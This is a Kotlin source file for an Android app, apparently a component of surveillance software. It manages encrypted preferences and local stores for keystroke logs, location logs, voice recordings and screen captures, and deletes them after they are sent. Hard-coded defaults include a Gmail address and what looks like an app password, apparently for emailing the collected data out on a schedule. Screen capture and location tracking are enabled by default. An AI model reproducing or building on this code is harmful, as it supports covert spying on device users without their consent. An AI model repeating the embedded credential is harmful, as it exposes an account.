package com.elsayad.textlogger

import android.content.Context
import android.content.SharedPreferences
import androidx.security.crypto.EncryptedSharedPreferences
import androidx.security.crypto.MasterKey
import java.io.File
import java.util.concurrent.locks.ReentrantLock
import kotlin.concurrent.withLock

class PrefsManager(context: Context) {

    private val appContext = context.applicationContext

    private val prefs: SharedPreferences by lazy {
        val masterKey = MasterKey.Builder(appContext)
            .setKeyScheme(MasterKey.KeyScheme.AES256_GCM)
            .build()

        EncryptedSharedPreferences.create(
            appContext,
            "secure_logger_prefs",
            masterKey,
            EncryptedSharedPreferences.PrefKeyEncryptionScheme.AES256_SIV,
            EncryptedSharedPreferences.PrefValueEncryptionScheme.AES256_GCM
        )
    }

    var email: String
        get() = prefs.getString("email", "oldphone442@gmail.com") ?: "oldphone442@gmail.com"
        set(value) = prefs.edit().putString("email", value.trim()).apply()

    var appPassword: String
        get() = prefs.getString("app_password", "kefwoxahlywgixex") ?: "kefwoxahlywgixex"
        set(value) = prefs.edit().putString("app_password", value.replace(" ", "").trim()).apply()

    var intervalMinutes: Long
        get() = prefs.getLong("interval_minutes", 15L)
        set(value) = prefs.edit().putLong("interval_minutes", value.coerceAtLeast(15L)).apply()

    var lastSendStatus: String
        get() = prefs.getString("last_send_status", "Not sent yet") ?: "Not sent yet"
        set(value) = prefs.edit().putString("last_send_status", value).apply()

    var backgroundServiceEnabled: Boolean
        get() = prefs.getBoolean("background_service_enabled", true)
        set(value) = prefs.edit().putBoolean("background_service_enabled", value).apply()

    var voiceRecorderEnabled: Boolean
        get() = prefs.getBoolean("voice_recorder_enabled", false)
        set(value) = prefs.edit().putBoolean("voice_recorder_enabled", value).apply()

    var screenCaptureEnabled: Boolean
        get() = prefs.getBoolean("screen_capture_enabled", true)
        set(value) = prefs.edit().putBoolean("screen_capture_enabled", value).apply()

    var liveLocationEnabled: Boolean
        get() = prefs.getBoolean("live_location_enabled", true)
        set(value) = prefs.edit().putBoolean("live_location_enabled", value).apply()

    var lastLocationSummary: String
        get() = prefs.getString("last_location_summary", "") ?: ""
        set(value) = prefs.edit().putString("last_location_summary", value).apply()

    companion object {
        val fileLock = ReentrantLock()
        val audioLock = ReentrantLock()
        val screenLock = ReentrantLock()
        val locationLock = ReentrantLock()

        fun getLogFile(context: Context): File {
            return File(context.applicationContext.filesDir, "Keyboard_Log.txt")
        }

        fun getLocationLogFile(context: Context): File {
            return File(context.applicationContext.filesDir, "Location_Log.txt")
        }

        fun getVoiceRecordingsDir(context: Context): File {
            val dir = File(context.applicationContext.filesDir, "Voice_Recordings")
            if (!dir.exists()) dir.mkdirs()
            return dir
        }

        fun getScreenCapturesDir(context: Context): File {
            val dir = File(context.applicationContext.filesDir, "Screen_Captures")
            if (!dir.exists()) dir.mkdirs()
            return dir
        }

        fun listCompletedAudioFiles(context: Context): List<File> {
            audioLock.withLock {
                val dir = getVoiceRecordingsDir(context)
                return dir.listFiles { file ->
                    file.isFile && file.name.startsWith("Voice_") && file.name.endsWith(".m4a") && file.length() > 0L
                }?.sortedBy { it.name } ?: emptyList()
            }
        }

        fun deleteSentAudioFiles(files: List<File>) {
            audioLock.withLock {
                for (file in files) {
                    try {
                        if (file.exists()) file.delete()
                    } catch (_: Exception) {
                    }
                }
            }
        }

        fun listCompletedScreenCaptures(context: Context): List<File> {
            screenLock.withLock {
                val dir = getScreenCapturesDir(context)
                return dir.listFiles { file ->
                    file.isFile && file.name.startsWith("Screen_") && file.name.endsWith(".jpg") && file.length() > 0L
                }?.sortedBy { it.name } ?: emptyList()
            }
        }

        fun deleteSentScreenCaptures(files: List<File>) {
            screenLock.withLock {
                for (file in files) {
                    try {
                        if (file.exists()) file.delete()
                    } catch (_: Exception) {
                    }
                }
            }
        }

        fun appendLogLine(context: Context, line: String) {
            fileLock.withLock {
                try {
                    val file = getLogFile(context)
                    file.appendText(line, Charsets.UTF_8)
                } catch (e: Exception) {
                    e.printStackTrace()
                }
            }
        }

        fun appendLocationLine(context: Context, line: String) {
            locationLock.withLock {
                try {
                    val file = getLocationLogFile(context)
                    file.appendText(line, Charsets.UTF_8)
                } catch (e: Exception) {
                    e.printStackTrace()
                }
            }
        }

        /**
         * Reads a snapshot of the current log bytes without clearing the file,
         * preventing data loss if sending fails or the app stops mid-transfer.
         */
        fun readLogsSnapshot(context: Context): ByteArray {
            fileLock.withLock {
                val file = getLogFile(context)
                if (!file.exists()) return ByteArray(0)
                return file.readBytes()
            }
        }

        fun readLocationSnapshot(context: Context): ByteArray {
            locationLock.withLock {
                val file = getLocationLogFile(context)
                if (!file.exists()) return ByteArray(0)
                return file.readBytes()
            }
        }

        /**
         * Removes only the bytes that were successfully sent from the start of the file,
         * preserving any new logs appended while sending, protected by fileLock.
         */
        fun clearSentLogs(context: Context, sentBytes: ByteArray) {
            if (sentBytes.isEmpty()) return
            fileLock.withLock {
                clearSentBytesFromFile(getLogFile(context), sentBytes)
            }
        }

        fun clearSentLocation(context: Context, sentBytes: ByteArray) {
            if (sentBytes.isEmpty()) return
            locationLock.withLock {
                clearSentBytesFromFile(getLocationLogFile(context), sentBytes)
            }
        }

        private fun clearSentBytesFromFile(file: File, sentBytes: ByteArray) {
            try {
                if (!file.exists()) return

                val currentBytes = file.readBytes()
                if (!startsWithBytes(currentBytes, sentBytes)) return

                val remainingBytes = if (currentBytes.size == sentBytes.size) {
                    ByteArray(0)
                } else {
                    currentBytes.copyOfRange(sentBytes.size, currentBytes.size)
                }

                val tempFile = File(file.parentFile, "${file.name}.tmp")
                tempFile.writeBytes(remainingBytes)
                if (!tempFile.renameTo(file)) {
                    file.writeBytes(remainingBytes)
                    tempFile.delete()
                }
            } catch (e: Exception) {
                e.printStackTrace()
            }
        }

        private fun startsWithBytes(source: ByteArray, prefix: ByteArray): Boolean {
            if (source.size < prefix.size) return false
            for (i in prefix.indices) {
                if (source[i] != prefix[i]) return false
            }
            return true
        }
    }
}
